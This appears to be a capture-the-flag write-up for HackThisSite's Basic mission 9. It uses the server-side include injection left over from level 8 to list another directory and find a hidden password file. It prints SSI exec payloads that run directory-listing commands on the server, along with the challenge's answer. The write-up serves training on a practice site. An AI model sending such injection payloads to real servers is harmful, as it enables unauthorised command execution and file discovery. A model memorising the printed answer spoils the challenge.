# **Basic 9 – Writeup**

## **Challenge Summary**
The password file for this level is hidden inside:

```txt
/var/www/hackthissite.org/html/missions/basic/9/
```

However, Level 9 gives no input box at all. This indicates the real exploit doesn’t live here. The vulnerability from **Level 8 (SSI injection)** is still active and becomes the doorway into Level 9.

## **Understanding the Setup**
Since Level 9 has no form or input, the only way to interact with the system is through the leftover SSI hole in Level 8.

Recall that Level 8 allowed arbitrary commands such as:

```html
<!--#exec cmd="ls"-->
```

To escape its temporary folder, we previously used:

```html
<!--#exec cmd="ls ../"-->
```

Now we need to take this further and reach the Level 9 directory.

## **Expanding the Directory Traversal**

### **Option 1: Relative Path Traversal**
From Level 8’s vulnerable `.shtml` environment, move up two directories and enter Level 9:

```html
<!--#exec cmd="ls ../../9"-->
```

### **Option 2: Absolute Path**
Or directly reference the full directory path:

```html
<!--#exec cmd="ls /var/www/hackthissite.org/html/missions/basic/9/"-->
```

Both yield the same result.

## **Output Reveals the Hidden File**
The server responds with something similar to:

```txt
Hi, index.php p91e283zc3.php! Your name contains 24 characters.
```

This exposes the Level 9 password file:

```txt
p91e283zc3.php
```

## **Retrieving the Password**
Open it in your browser:

```txt
https://www.hackthissite.org/missions/basic/9/p91e283zc3.php
```

It displays:

```txt
cb2471e5
```

## **Final Answer**
```txt
cb2471e5
```

## **Final Notes**
- Level 9 is solved entirely using Level 8’s SSI vulnerability.
- No input in Level 9 means the real flaw was introduced earlier.
- Directory traversal through SSI reveals the hidden password file.

